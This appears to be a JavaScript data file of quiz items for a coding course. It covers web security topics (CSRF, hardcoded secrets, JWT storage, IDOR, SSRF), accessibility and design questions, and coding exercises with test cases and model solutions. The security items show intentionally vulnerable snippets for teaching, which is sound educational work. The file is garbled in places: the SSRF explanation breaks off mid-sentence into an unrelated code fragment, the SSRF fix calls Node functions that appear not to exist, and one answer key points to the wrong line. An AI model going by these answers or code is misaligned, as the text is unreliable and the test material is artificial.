      { text:'Browsers automatically attach cookies to requests regardless of which site initiated them, so a malicious page can trigger a form POST (or fetch, if CORS allows) to the bank\'s endpoint and the victim\'s browser will include their valid session cookie — the standard fix is a CSRF token tied to the session that must be included in the request body and verified server-side, plus SameSite cookie attributes', correct:true },
      { text:'The fix is to switch from cookies to localStorage for session storage, which fully solves it', correct:false },
      { text:'This can only happen over HTTP, never HTTPS', correct:false }
    ],
    explanation:'This is exactly what Cross-Site Request Forgery exploits: cookies are attached by the browser based on the target domain, not the origin of the page making the request, so a hostile page can silently submit a form to the bank\'s domain and ride on the victim\'s already-authenticated session. A CSRF token (a secret value the legitimate app embeds in its own forms/requests and the server verifies) breaks this because the attacker\'s page has no way to know or fetch that token. `SameSite=Lax/Strict` cookies add a strong complementary layer by refusing to send the cookie on many cross-site requests in the first place.'
  },
  {
    id:'sec-04', track:'security', type:'spot', difficulty:'medium', concepts:['secrets'],
    title:'Hardcoded secret',
    whyMatters:'Hardcoded secrets in source code are permanently exposed — deleting them in a later commit doesn\'t remove them from git history. Automated scanners constantly mine public repos for leaked keys.',
    prompt:'This file is committed to a public repository. Click the line containing the security issue.',
    hints:['Look for a line that contains a literal string starting with "sk_live_" — that\'s a live API key.', 'Secrets should never appear as string literals in source code — they belong in environment variables.'],
    code:[
      'const stripe = require("stripe");',
      'const STRIPE_SECRET_KEY = "sk_live_51H8x...redacted...";',
      'const client = stripe(STRIPE_SECRET_KEY);',
      'module.exports = client;'
    ],
    answerLine:1,
    explanation:'A live secret key hardcoded directly into source that gets committed to version control is permanently exposed — even deleting it in a later commit doesn\'t remove it from git history, and anyone with repo access (or who finds a public leak) can use it to make authenticated charges on the account. Secrets belong in environment variables or a secrets manager, loaded at runtime (`process.env.STRIPE_SECRET_KEY`), never in source.'
  },
  {
    id:'sec-05', track:'security', type:'mcq', difficulty:'hard', concepts:['jwt','xss','csrf','authentication'],
    title:'Insecure JWT storage',
    whyMatters:'localStorage vs httpOnly cookie is an actively debated security tradeoff. localStorage is XSS-accessible but CSRF-safe; httpOnly cookies are XSS-safe but CSRF-vulnerable. Neither is universally correct.',
    prompt:'A single-page app stores its JWT access token in `localStorage` so JavaScript can attach it to API requests. What\'s the main security tradeoff versus an httpOnly cookie, and why does it matter?',
    hints:['Can JavaScript running on the page read localStorage? Can it read httpOnly cookies?', 'Cookies are sent automatically with requests — localStorage tokens must be manually attached.'],
    options:[
      { text:'There\'s no real difference in security between the two approaches', correct:false },
      { text:'`localStorage` is fully readable by any JavaScript running on the page, so a successful XSS attack anywhere on the site can steal the token directly — an httpOnly cookie is inaccessible to JavaScript entirely, so XSS alone can\'t exfiltrate it (though the app then needs CSRF protections since cookies are sent automatically)', correct:true },
      { text:'`localStorage` tokens expire automatically after 5 minutes for security, cookies don\'t', correct:false },
      { text:'httpOnly cookies can\'t be used for authentication at all', correct:false }
    ],
    explanation:'This is a genuine, actively-debated security tradeoff rather than a one-sided mistake: localStorage is convenient and avoids CSRF concerns since nothing is sent automatically, but any XSS vulnerability anywhere on the page grants full read access to whatever is in localStorage, including the token. httpOnly cookies close that specific door (JS literally cannot read them) but reopen the CSRF door instead, which then needs its own mitigations (CSRF tokens, SameSite). Neither option is "just correct" — the choice depends on what other defenses are already in place.'
  },
  {
    id:'sec-06', track:'security', type:'mcq', difficulty:'hard', concepts:['idor','authorization'],
    title:'IDOR (Insecure Direct Object Reference)',
    whyMatters:'Authentication ("are you logged in?") and authorization ("can you access this?") are separate. IDOR bugs let authenticated users access any other user\'s data by guessing or enumerating IDs.',
    prompt:'This endpoint returns invoice data. It requires a valid login, but any logged-in user can view any other user\'s invoice by simply changing the ID in the URL. What\'s the missing check?',
    hints:['requireAuth only checks that the user IS logged in — it doesn\'t check ownership.', 'After fetching the invoice, the handler needs to compare the invoice\'s owner against the requesting user.'],
    code:[
      'app.get("/invoices/:id", requireAuth, async (req, res) => {',
      '  const invoice = await Invoice.findById(req.params.id);',
      '  res.json(invoice);',
      '});'
    ],
    options:[
      { text:'Nothing is missing; `requireAuth` is sufficient protection for this route', correct:false },
      { text:'The handler authenticates *who* the user is but never authorizes whether *this specific user* is allowed to see *this specific invoice* — it needs an ownership check like `if (invoice.userId !== req.user.id) return res.status(403).end();` before returning the data', correct:true },
      { text:'The route should require an API key instead of session-based auth', correct:false },
      { text:'MongoDB IDs are inherently unguessable, so this isn\'t actually exploitable', correct:false }
    ],
    explanation:'This is the classic IDOR pattern: authentication ("are you logged in") and authorization ("are you allowed to access *this* resource") are separate concerns, and this handler only implements the first one. Any authenticated user can enumerate or guess IDs and pull back data belonging to other users, because nothing ever compares the requested resource\'s owner against the requesting user\'s identity. The fix requires an explicit per-resource ownership/permission check, not just a login gate.'
  },
  {
    id:'sec-07', track:'security', type:'fix', difficulty:'gotcha', concepts:['ssrf'],
    title:'SSRF via unchecked URL fetch',
    whyMatters:'SSRF lets attackers use the server as a proxy to reach internal infrastructure — databases, cloud metadata endpoints (169.254.169.254), and internal admin panels. A server-side fetch of user-supplied URLs is the attack vector.',
    prompt:'This "import from URL" feature lets an attacker read internal-only services (like cloud metadata endpoints) by pointing the URL at internal infrastructure instead of a public image. Pick the fix.',
    hints:['The fix isn\'t error handling or timeouts — it\'s preventing the server from accessing internal targets entirely.', 'Resolve the hostname and check if the IP is in a private/loopback/link-local range before fetching.'],
    solutionCode:'const { URL } = require("url");\nconst net = require("net");\napp.post("/import-avatar", requireAuth, async (req, res) => {\n  const { imageUrl } = req.body;\n  const parsed = new URL(imageUrl);\n  if (parsed.protocol !== "https:") return res.status(400).json({ error: "HTTPS only" });\n  const addr = await dnsLookup(parsed.hostname);\n  if (net.isPrivate(addr) || net.isLoopback(addr)) return res.status(400).json({ error: "Forbidden" });\n  const response = await fetch(imageUrl);\n  const buffer = await response.buffer();\n  saveAvatar(req.user.id, buffer);\n  res.json({ ok: true });\n});',
    code:[
      'app.post("/import-avatar", requireAuth, async (req, res) => {',
      '  const { imageUrl } = req.body;',
      '  const response = await fetch(imageUrl);',
      '  const buffer = await response.buffer();',
      '  saveAvatar(req.user.id, buffer);',
      '  res.json({ ok: true });',
      '});'
    ],
    options:[
      { text:'Validate and restrict the target before fetching: resolve the hostname, reject private/internal/loopback IP ranges and the cloud metadata address (169.254.169.254), enforce an allowlist of protocols (https only) and ideally known-safe domains, and consider proxying through an isolated fetcher with no access to internal networks', correct:true },
      { text:'Add a try/catch around the `fetch` call so failures don\'t crash the server', correct:false },
      { text:'Rename `imageUrl` to `avatarUrl` for clarity', correct:false },
      { text:'Increase the request timeout so slow internal responses don\'t fail', correct:false }
    ],
    explanation:'Server-Side Request Forgery happens when a server fetches a URL supplied by the client with no restriction on *where* that URL can point — the server itself becomes a proxy an attacker can use to reach internal-only services (databases, internal admin panels, or cloud metadata endpoints like AWS\'s 169.254.169.254, whength / pageSize) || 1 }; }',
  },

  /* ============ UI/UX DESIGN PRINCIPLES ============ */
  {
    id:'ui-ux-01', track:'ui-ux', type:'mcq', difficulty:'easy', concepts:['color','contrast','accessibility'],
    title:'Color contrast ratio FAIL',
    whyMatters:'A real healthcare app was sued because users with low vision could not read gray text on light gray backgrounds. WCAG contrast ratios are legally enforceable in many countries.',
    prompt:'You have a light gray `#9CA3AF` text on a white `#FFFFFF` background. The contrast ratio is ~3.2:1. Which statement is correct?',
    options:[
      { text:'It passes WCAG AA for normal text (requires 4.5:1) but fails for large text', correct:false },
      { text:'It fails WCAG AA for normal text (requires 4.5:1) but passes for large text (requires 3:1)', correct:true },
      { text:'It passes WCAG AA for both normal and large text', correct:false },
      { text:'WCAG does not specify color contrast requirements for text', correct:false }
    ],
    hints:[
      'WCAG AA normal text requires 4.5:1 contrast. Large text (18px+ bold or 24px+ regular) requires 3:1.',
      '3.2:1 is above 3:1 but below 4.5:1 — so it passes for which size?'
    ],
    explanation:'WCAG AA requires 4.5:1 for normal text and 3:1 for large text. 3.2:1 passes the large text threshold but fails normal text. A real-world fix would be darkening the gray to ~#6B7280 (Gray 500, ratio 4.6:1) for normal text, keeping #9CA3AF only for labels/metadata at larger sizes.'
  },
  {
    id:'ui-ux-02', track:'ui-ux', type:'mcq', difficulty:'medium', concepts:['typography','type-scale','readability'],
    title:'Paragraph measure gotcha',
    whyMatters:'A content site redesigned and saw read-time drop 40%. The culprit: lines were too long (120+ characters). Line length is a scientifically measurable usability factor.',
    prompt:'Research shows optimal line length for body text readability is 45-75 characters. Which CSS property enforces this most effectively?',
    options:[
      { text:'max-width: 65ch', correct:true },
      { text:'width: 65%', correct:false },
      { text:'line-height: 1.6', correct:false },
      { text:'max-width: 600px', correct:false }
    ],
    hints:[
      'The `ch` unit equals the width of the "0" (zero) character in the current font.',
      'Only one option ties the width to the font size itself, making it responsive.'
    ],
    explanation:'`max-width: 65ch` sets the width to 65 zero-characters of the current font. This scales automatically with font-size and font-family, ensuring optimal readability at any screen size or user zoom level. Pixel-based limits (600px) break on small screens; percentage (65%) doesn\'t constrain the actual character count; line-height affects vertical spacing but not horizontal measure.'
  },
  {
    id:'ui-ux-03', track:'ui-ux', type:'spot', difficulty:'medium', concepts:['accessibility','keyboard','focus'],
    title:'Missing keyboard accessibility',
    whyMatters:'A <div> with onClick is not focusable, not announced, and not keyboard-operable. Screen reader and keyboard-only users are silently excluded from interacting with custom controls built this way.',
    prompt:'This custom toggle switch looks great visually but screen reader users can\'t interact with it. Click the line that needs the most critical change.',
    code:[
      '<div class="toggle-switch" onclick="toggleTheme()">',
      '  <div class="toggle-knob"></div>',
      '  <span>Dark mode</span>',
      '</div>'
    ],
    answerLine:0,
    hints:[
      'Look at line 1 — is a <div> keyboard-focusable by default?',
      'Interactive controls need role, tabindex, and keyboard event handlers.',
      'A <div> with onClick is not focusable, not announced, and not keyboard-operable.'
    ],
    explanation:'Line 1 uses a `<div>` with `onclick` but no `role`, no `tabindex`, and no keyboard event handlers. Screen readers don\'t announce it as interactive, keyboard users can\'t tab to it, and pressing Enter/Space does nothing. Fix: use `<button>` (natively focusable and keyboard-operable) or add `role="switch" tabindex="0" aria-checked="false"` with onKeyDown handlers for Enter and Space.'
  },
  {
    id:'ui-ux-04', track:'ui-ux', type:'fix', difficulty:'hard', concepts:['design-system','dark-mode','design-tokens'],
    title:'Broken design token swap',
    whyMatters:'Per-component dark mode overrides are brittle and incomplete. New components often miss dark styles. Design tokens (CSS custom properties) ensure every component gets both themes automatically.',
    prompt:'A developer implemented dark mode by directly overriding colors per component instead of using design tokens. The result: some components stay light in dark mode. Which fix correctly implements token-based theming?',
    code:[
      '.header { background: #ffffff; color: #111827; }',
      '[data-theme="dark"] .header { background: #0f172a; }',
      '.sidebar { background: #f8fafc; color: #334155; }',
      '[data-theme="dark"] .sidebar { background: #1e293b; }',
      '.card { background: #ffffff; color: #111827; }',
    ],
    options:[
      { text:'Define CSS custom properties for each color role and reference them in components, then redeclare the custom properties in [data-theme="dark"]', correct:true },
      { text:'Use JavaScript to iterate all elements and swap colors on theme change', correct:false },
      { text:'Override each component\'s dark styles with !important', correct:false },
      { text:'Create a separate dark-mode.css file loaded when dark mode is active', correct:false }
    ],
    hints:[
      'The problem is that every component needs custom dark styles. What if a new component is added and its dark styles are forgotten?',
      'Design tokens centralize the color definitions. Each component references the token, not a literal color.',
      'With custom properties on :root, overriding the token in [data-theme="dark"] automatically updates every component.'
    ],
    explanation:'The correct approach is CSS custom properties (design tokens). Define `--bg-primary`, `--text-primary`, `--border-color` on `:root` with light values, then redeclare them in `[data-theme="dark"]`. Components use `var(--bg-primary)` — no per-component dark overrides needed, no risk of missing a component, and new components get dark mode for free.',
    solutionCode:':root { --bg-primary: #ffffff; --text-primary: #111827; --bg-sidebar: #f8fafc; } [data-theme="dark"] { --bg-primary: #0f172a; --text-primary: #f1f5f9; --bg-sidebar: #1e293b; } .header, .card { background: var(--bg-primary); color: var(--text-primary); } .sidebar { background: var(--bg-sidebar); color: var(--text-primary); }'
  },

  /* ============ FOUNDATION EXAM REFRESHERS ============ */
  {
    id:'exam-refresher-01', track:'html', type:'spot', difficulty:'easy', concepts:['accessibility','html'],
    title:'HTML & CSS Structure Review',
    whyMatters:'Empty alt text on profile avatars makes the image invisible to screen readers. Informational images need descriptive alt text so assistive technology conveys who the profile belongs to.',
    prompt:'This profile card has an accessibility issue. Click the line that needs to change.',
    code:[
      '<div class="profile-card">',
      '  <img src="avatar.jpg" alt="">',
      '  <h3>John Doe</h3>',
      '  <span class="role">Developer</span>',
      '  <a href="mailto:john@dev.com">Email</a>',
      '</div>'
    ],
    answerLine:2,
    hints:['Read the prompt again — it says accessibility issue. What is an empty alt attribute good for?', 'See lesson: <a href="#" onclick="VIEW.lessonId=\'html\';renderApp()">HTML Chapter 1 — Semantic Elements</a>'],
    explanation:'The alt="" on the avatar image is empty. While decorative images can have empty alt, a profile avatar is informational and needs descriptive alt text like "John Doe avatar" so screen reader users know whose profile this is. Fix: alt="John Doe avatar".'
  },
  {
    id:'exam-refresher-02', track:'css', type:'mcq', difficulty:'easy', concepts:['css-grid','responsive','layout'],
    title:'CSS Layout & Responsiveness Review',
    whyMatters:'Flexbox vs Grid is the most common CSS interview question. Understanding their strengths determines how you build layouts.',
    prompt:'You have a card grid that should display 3 columns on desktop, 2 on tablet, and 1 on mobile. The cards should have equal height regardless of content. Which approach is best?',
    options:[
      { text:'display: grid; grid-template-columns: repeat(3, 1fr); with media queries changing repeat count', correct:true },
      { text:'display: flex; flex-wrap: wrap; with flex-basis: 33%;', correct:false },
      { text:'float: left; width: 33.33%;', correct:false },
      { text:'display: table; with table-cell', correct:false }
    ],
    hints:['Grid has built-in support for responsive layouts with auto-fit/minmax, and equal-height columns come naturally.', 'See lesson: <a href="#" onclick="VIEW.lessonId=\'css\';renderApp()">CSS Chapter 6 — Grid Layout</a>'],
    explanation:'CSS Grid is the best choice: `grid-template-columns: repeat(3, 1fr)` gives equal-width columns with equal height by default (grid items stretch to fill the row). Media queries cleanly change the repeat count. Flexbox with flex-wrap doesn\'t guarantee equal height rows without extra work, and float/table are outdated approaches.'
  },
  {
    id:'exam-refresher-03', track:'jscore', type:'code', difficulty:'easy', concepts:['arrays','methods','iteration'],
    title:'JavaScript Array Methods Review',
    whyMatters:'Array methods (map, filter, reduce) are used in every React component, every data pipeline, every API response handler.',
    prompt:'Write a function analyzeScores(scores) that takes an array of numbers and returns { passed: number (scores >= 60), failed: number, average: number (rounded to 1 decimal), highest: number, lowest: number }.\nIf scores is empty or not an array, return { passed:0, failed:0, average:0, highest:0, lowest:0 }.',
    functionSignature:'function analyzeScores(scores)',
    starterCode:'function analyzeScores(scores) {\n  // Your code here\n}',
    testCases:[
      { input:[[70, 85, 45, 90, 60]], expected:{ passed:4, failed:1, average:70.0, highest:90, lowest:45 }, description:'Mixed scores' },
      { input:[[30, 40, 50]], expected:{ passed:0, failed:3, average:40.0, highest:50, lowest:30 }, description:'All failed' },
      { input:[[100, 100, 100]], expected:{ passed:3, failed:0, average:100.0, highest:100, lowest:100 }, description:'Perfect scores' },
      { input:[[]], expected:{ passed:0, failed:0, average:0, highest:0, lowest:0 }, description:'Empty array' },
      { input:[null], expected:{ passed:0, failed:0, average:0, highest:0, lowest:0 }, description:'Null input' }
    ],
    hints:[
      'Check if scores is an array: Array.isArray(scores). If not, return defaults.',
      'Use filter for passed/failed counts, reduce for sum, Math.max/Math.min for highest/lowest.',
      'Round average to 1 decimal: Math.round(sum / scores.length * 10) / 10',
      'See lesson: <a href="#" onclick="VIEW.lessonId=\'javascript\';renderApp()">JS Chapter 4 — Arrays & Methods</a>'
    ],
    solutionCode:'function analyzeScores(scores) { if (!Array.isArray(scores) || scores.length === 0) return { passed:0, failed:0, average:0, highest:0, lowest:0 }; var passed = scores.filter(function(s){ return s >= 60; }).length; var failed = scores.length - passed; var sum = scores.reduce(function(a,b){ return a + b; }, 0); var avg = Math.round(sum / scores.length * 10) / 10; var highest = Math.max.apply(null, scores); var lowest = Math.min.apply(null, scores); return { passed:passed, failed:failed, average:avg, highest:highest, lowest:lowest }; }',
    explanation:'This refresher tests: Array.isArray() for type checking (defensive coding), filter/map/reduce for data transformation (functional programming), Math.max/min with spread for extremes, and rounding arithmetic. These patterns appear in every real-world data display component.'
  },
  {
    id:'exam-frontend-01', track:'foundation-exam', type:'code', difficulty:'hard', concepts:['html','css','xss','defensive-coding'],
    title:'User Profile Card Builder',
    whyMatters:'This challenge tests everything you learned — semantic thinking, data transformation, defensive coding, and clean output. Real frontend work is combining these skills every day.',
    prompt:'Write a function buildProfile(user) that takes a user object and returns an HTML string for a profile card.\n\nThe user object: { name, age, email, role, skills[], active (bool), avatar (optional url) }\n\nRequirements:\n1. Return a <div class="profile-card"> containing:\n   - Avatar: <img class="profile-avatar" src="..."> (use avatar if provided, else "https://via.placeholder.com/80")\n   - Name: <h3 class="profile-name">name</h3>\n   - Role: <span class="profile-role">role</span>\n   - Email as a mailto link: <a href="mailto:...">...</a>\n   - Active status: <span class="profile-status">Active</span> or <span class="profile-status inactive">Inactive</span> based on user.active\n   - Skills: <div class="profile-skills"> containing <span class="skill-tag">skill</span> for each skill\n2. If user is null/undefined, return an empty string\n3. If user.name is missing, return an empty string\n4. Sort skills alphabetically\n5. Escape all text content to prevent XSS',
    functionSignature:'function buildProfile(user)',
    starterCode:'function buildProfile(user) {\n  // Your code here\n  return "";\n}\n\nfunction escHtml(str) {\n  return String(str).replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;").replace(/"/g,"&quot;");\n}',
    testCases:[
      { input:[{ name:'Alice', age:28, email:'alice@dev.com', role:'Frontend Engineer', skills:['React','CSS','JS'], active:true }], expected:'<div class="profile-card"><img class="profile-avatar" src="https://via.placeholder.com/80"><h3 class="profile-name">Alice</h3><span class="profile-role">Frontend Engineer</span><a href="mailto:alice@dev.com">alice@dev.com</a><span class="profile-status">Active</span><div class="profile-skills"><span class="skill-tag">CSS</span><span class="skill-tag">JS</span><span class="skill-tag">React</span></div></div>', description:'Basic profile with all fields' },
      { input:[{ name:'Bob', age:35, email:'bob@work.com', role:'Designer', skills:['Figma','UI'], active:false }], expected:'<div class="profile-card"><img class="profile-avatar" src="https://via.placeholder.com/80"><h3 class="profile-name">Bob</h3><span class="profile-role">Designer</span><a href="mailto:bob@work.com">bob@work.com</a><span class="profile-status inactive">Inactive</span><div class="profile-skills"><span class="skill-tag">Figma</span><span class="skill-tag">UI</span></div></div>', description:'Inactive user profile' },
      { input:[{ name:'Carol', age:42, email:'carol@co.com', role:'Manager', skills:['Leadership','Agile'], active:true, avatar:'https://example.com/avatar.jpg' }], expected:'<div class="profile-card"><img class="profile-avatar" src="https://example.com/avatar.jpg"><h3 class="profile-name">Carol</h3><span class="profile-role">Manager</span><a href="mailto:carol@co.com">carol@co.com</a><span class="profile-status">Active</span><div class="profile-skills"><span class="skill-tag">Agile</span><span class="skill-tag">Leadership</span></div></div>', description:'Custom avatar URL' },
      { input:[null], expected:'', description:'Null user returns empty string' },
      { input:[{}], expected:'', description:'Missing name returns empty string' }
    ],
    hints:[
      'Check that user and user.name exist before accessing properties',
      'Use escHtml() on name, role, email, and each skill to prevent XSS',
      'Sort skills alphabetically with skills.slice().sort()',
      'The avatar img uses user.avatar if truthy, otherwise the placeholder URL',
      'See lesson: <a href="#" onclick="VIEW.lessonId=\'html\';renderApp()">HTML Chapter 2 — Document Structure</a> | <a href="#" onclick="VIEW.lessonId=\'javascript\';renderApp()">JS Chapter 1 — Variables</a>'
    ],
    solutionCode:'function escHtml(s){return String(s).replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;").replace(/"/g,"&quot;");} function buildProfile(user){if(!user||!user.name)return"";var n=escHtml(user.name),r=escHtml(user.role||""),e=escHtml(user.email||""),a=user.avatar||"https://via.placeholder.com/80",st=user.active?"Active":"Inactive",sc=user.active?"":" inactive",sk=(user.skills||[]).slice().sort().map(function(s){return\'<span class="skill-tag">\'+escHtml(s)+\'</span>\'}).join("");return\'<div class="profile-card"><img class="profile-avatar" src="\'+a+\'"><h3 class="profile-name">\'+n+\'</h3><span class="profile-role">\'+r+\'</span><a href="mailto:\'+e+\'">\'+e+\'</a><span class="profile-status\'+sc+\'">\'+st+\'</span><div class="profile-skills">\'+sk+\'</div></div>\';}',
    explanation:'This challenge tests: null-safe checks (HTML/JS foundation), XSS prevention with escHtml (Security awareness), array sorting (JS methods), conditional rendering (JS logic), template literal HTML construction (component thinking). All skills needed for real frontend work.'
  },
  {
    id:'exam-frontend-02', track:'foundation-exam', type:'code', difficulty:'hard', concepts:['arrays','sorting','filtering','pagination'],
    title:'Task Manager Core Logic',
    whyMatters:'Real apps process lists of data — filter, sort, search, transform. This challenge combines object manipulation, array methods, defensive coding, and performance awareness in one function.',
    prompt:'Write a function manageTasks(tasks, options) that processes a task list.\n\ntasks: array of { id, title, status ("todo"|"in-progress"|"done"), priority (1-5), dueDate (ISO string), tags[] }\noptions: { filter?: "all"|"todo"|"in-progress"|"done", sortBy?: "priority"|"dueDate"|"title", search?: string, page?: number, pageSize?: number }\n\nRequirements:\n1. If tasks is not an array or is empty, return { tasks: [], total: 0, page: 1, totalPages: 1 }\n2. Filter by status if filter is not "all"\n3. If search string provided, filter tasks where title contains search (case-insensitive)\n4. Sort: by priority (descending, higher = first), by dueDate (ascending, earliest = first), or by title (alphabetical)\n5. Paginate: slice based on page and pageSize (default page=1, pageSize=5)\n6. Return { tasks: paginated[], total: matchingCount, page: currentPage, totalPages: number }',
    functionSignature:'function manageTasks(tasks, options)',
    starterCode:'function manageTasks(tasks, options) {\n  // Your code here\n  return { tasks: [], total: 0, page: 1, totalPages: 1 };\n}',
    testCases:[
      { input:[[], {}], expected:{ tasks:[], total:0, page:1, totalPages:1 }, description:'Empty tasks' },
      { input:[null, {}], expected:{ tasks:[], total:0, page:1, totalPages:1 }, description:'Null tasks' },
      { input:[[{ id:1, title:'Fix login', status:'todo', priority:5, dueDate:'2025-01-15', tags:['bug'] }, { id:2, title:'Add tests', status:'done', priority:3, dueDate:'2025-02-01', tags:['test'] }, { id:3, title:'Update docs', status:'in-progress', priority:2, dueDate:'2025-01-20', tags:['docs'] }], { filter:'todo' }], expected:{ tasks:[{ id:1, title:'Fix login', status:'todo', priority:5, dueDate:'2025-01-15', tags:['bug'] }], total:1, page:1, totalPages:1 }, description:'Filter by todo' },
      { input:[[{ id:1, title:'Fix login', status:'todo', priority:5, dueDate:'2025-01-15', tags:['bug'] }, { id:2, title:'Add tests', status:'done', priority:3, dueDate:'2025-02-01', tags:['test'] }, { id:3, title:'Update docs', status:'in-progress', priority:2, dueDate:'2025-01-20', tags:['docs'] }], { sortBy:'priority' }], expected:{ tasks:[{ id:1, title:'Fix login', status:'todo', priority:5, dueDate:'2025-01-15', tags:['bug'] }, { id:2, title:'Add tests', status:'done', priority:3, dueDate:'2025-02-01', tags:['test'] }, { id:3, title:'Update docs', status:'in-progress', priority:2, dueDate:'2025-01-20', tags:['docs'] }], total:3, page:1, totalPages:1 }, description:'Sort by priority descending' },
      { input:[[{ id:1, title:'Fix login bug', status:'todo', priority:5, dueDate:'2025-01-15', tags:['bug'] }, { id:2, title:'Add tests', status:'done', priority:3, dueDate:'2025-02-01', tags:['test'] }], { search:'bug' }], expected:{ tasks:[{ id:1, title:'Fix login bug', status:'todo', priority:5, dueDate:'2025-01-15', tags:['bug'] }], total:1, page:1, totalPages:1 }, description:'Search by title (case-insensitive)' },
      { input:[[{ id:1, title:'Task 1', status:'todo', priority:1, dueDate:'2025-01-01', tags:[] }, { id:2, title:'Task 2', status:'todo', priority:2, dueDate:'2025-01-02', tags:[] }, { id:3, title:'Task 3', status:'todo', priority:3, dueDate:'2025-01-03', tags:[] }], { page:1, pageSize:2 }], expected:{ tasks:[{ id:1, title:'Task 1', status:'todo', priority:1, dueDate:'2025-01-01', tags:[] }, { id:2, title:'Task 2', status:'todo', priority:2, dueDate:'2025-01-02', tags:[] }], total:3, page:1, totalPages:2 }, description:'Pagination page 1 of 2' },
      { input:[[{ id:1, title:'Task 1', status:'todo', priority:1, dueDate:'2025-01-01', tags:[] }, { id:2, title:'Task 2', status:'todo', priority:2, dueDate:'2025-01-02', tags:[] }, { id:3, title:'Task 3', status:'todo', priority:3, dueDate:'2025-01-03', tags:[] }], { page:2, pageSize:2 }], expected:{ tasks:[{ id:3, title:'Task 3', status:'todo', priority:3, dueDate:'2025-01-03', tags:[] }], total:3, page:2, totalPages:2 }, description:'Pagination page 2 of 2' }
    ],
    hints:[
      'Start with null/empty checks: if (!tasks || !Array.isArray(tasks) || tasks.length === 0) return default',
      'Use .filter() for status filtering and search filtering',
      'For sorting: make a copy with .slice() before .sort() to avoid mutating the original',
      'Priority sort: b.priority - a.priority (descending). Due date sort: new Date(a.dueDate) - new Date(b.dueDate)',
      'See lesson: <a href="#" onclick="VIEW.lessonId=\'javascript\';renderApp()">JS Chapter 4 — Arrays & Methods</a> | <a href="#" onclick="VIEW.lessonId=\'typescript\';renderApp()">TS Chapter 2 — Objects & Interfaces</a>'
    ],
    solutionCode:'function manageTasks(tasks, options) { if (!tasks || !Array.isArray(tasks) || tasks.length === 0) return { tasks:[], total:0, page:1, totalPages:1 }; var opts = options || {}; var filtered = tasks.slice(); if (opts.filter && opts.filter !== "all") { filtered = filtered.filter(function(t){ return t.status === opts.filter; }); } if (opts.search) { var q = opts.search.toLowerCase(); filtered = filtered.filter(function(t){ return t.title.toLowerCase().indexOf(q) !== -1; }); } if (opts.sortBy === "priority") { filtered.sort(function(a,b){ return b.priority - a.priority; }); } else if (opts.sortBy === "dueDate") { filtered.sort(function(a,b){ return new Date(a.dueDate) - new Date(b.dueDate); }); } else if (opts.sortBy === "title") { filtered.sort(function(a,b){ return a.title.localeCompare(b.title); }); } var page = opts.page || 1; var pageSize = opts.pageSize || 5; var start = (page - 1) * pageSize; var paged = filtered.slice(start, start + pageSize); return { tasks: paged, total: filtered.length, page: page, totalPages: Math.ceil(filtered.length / pageSize) || 1 }; }',
    explanation:'This challenge tests: input validation (defensive coding), array filtering by multiple criteria, stable sorting with comparator functions, pagination math (slice offsets, ceiling division), and returning structured results. These are the core data-processing patterns used in every frontend app with lists, tables, or search.'
  },
  {
    id:'exam-frontend-03', track:'foundation-exam', type:'code', difficulty:'hard', concepts:['typescript','generics','type-safety'],
    title:'Type-safe generic function',
    whyMatters:'Generics are what separate "TypeScript user" from "TypeScript power user." Every serious TypeScript codebase uses generics for reusable, type-safe utilities.',
    prompt:'Write a generic function `firstOrNull<T>(arr: T[], predicate: (item: T) => boolean): T | null` that returns the first element satisfying the predicate, or null if none found.\n\nIf arr is null/undefined or empty, return null.',
    functionSignature:'function firstOrNull(arr, predicate)',
    starterCode:'function firstOrNull(arr, predicate) {\n  // Your code here\n  return null;\n}',
    testCases:[
      { input:[[1, 2, 3, 4, 5], function(n){ return n > 3; }], expected:4, description:'Numbers: first > 3 is 4' },
      { input:[['apple', 'banana', 'cherry'], function(s){ return s.startsWith('b'); }], expected:'banana', description:'Strings: first starting with b' },
      { input:[[{id:1},{id:2},{id:3}], function(o){ return o.id === 2; }], expected:{id:2}, description:'Objects: first with id === 2' },
      { input:[[1, 2, 3], function(n){ return n > 10; }], expected:null, description:'No match returns null' },
      { input:[null, function(n){ return true; }], expected:null, description:'Null array returns null' },
      { input:[[], function(n){ return true; }], expected:null, description:'Empty array returns null' }
    ],
    hints:[
      'Check if arr is null/undefined or length is 0 first.',
      'Use a simple for loop with the predicate test, returning the first match.',
      'If no match found after the loop, return null.'
    ],
    solutionCode:'function firstOrNull(arr, predicate) { if (!arr || !arr.length) return null; for (var i = 0; i < arr.length; i++) { if (predicate(arr[i])) return arr[i]; } return null; }',
    explanation:'A generic implementation works with any type: numbers, strings, objects, or custom types. The function signature ensures the predicate\'s parameter type matches the array element type. This pattern is used everywhere: finding items by ID, first matching search query, first element satisfying a condition.'
  },
  {
    id:'exam-frontend-04', track:'foundation-exam', type:'code', difficulty:'hard', concepts:['async','promises','concurrency'],
    title:'Concurrent Task Runner',
    whyMatters:'In high-performance apps, you often need to fetch dozens of assets/API endpoints but must limit concurrent requests to avoid crashing the server or browser. This tests advanced Promise coordination.',
    prompt:'Write a function runConcurrent(tasks, limit) that executes an array of async tasks (functions returning promises) concurrently, with a max concurrency limit.\n\nRequirements:\n1. Run at most `limit` tasks in parallel.\n2. As soon as one task finishes, start the next one in the queue.\n3. Return a Promise that resolves with an array of all results in the original order.\n4. If any task rejects/throws an error, immediately reject the main promise with that error.',
    functionSignature:'function runConcurrent(tasks, limit)',
    starterCode:'function runConcurrent(tasks, limit) {\n  // Your code here\n  return Promise.resolve([]);\n}',
    testCases:[
      {
        input:[
          [
            function(){ return new Promise(function(r){ setTimeout(function(){ r(1); }, 50); }); },
            function(){ return new Promise(function(r){ setTimeout(function(){ r(2); }, 20); }); },
            function(){ return new Promise(function(r){ setTimeout(function(){ r(3); }, 10); }); }
          ],
          2
        ],
        expected:[1, 2, 3],
        description:'Executes all tasks and resolves in correct order'
      },
      {
        input:[
          [
            function(){ return new Promise(function(r){ setTimeout(function(){ r('A'); }, 30); }); },
            function(){ return new Promise(function(_, rej){ setTimeout(function(){ rej(new Error('Fail')); }, 10); }); },
            function(){ return new Promise(function(r){ setTimeout(function(){ r('C'); }, 50); }); }
          ],
          2
        ],
        expected:'Fail',
        error:true,
        description:'Immediately rejects if any task fails'
      }
    ],
    hints:[
      'Keep track of the next task index to run, the active tasks count, and the results array.',
      'Recursively chain task executions: when a task resolves, start the next one if available.',
      'Reject the main promise immediately if any task throws.'
    ],
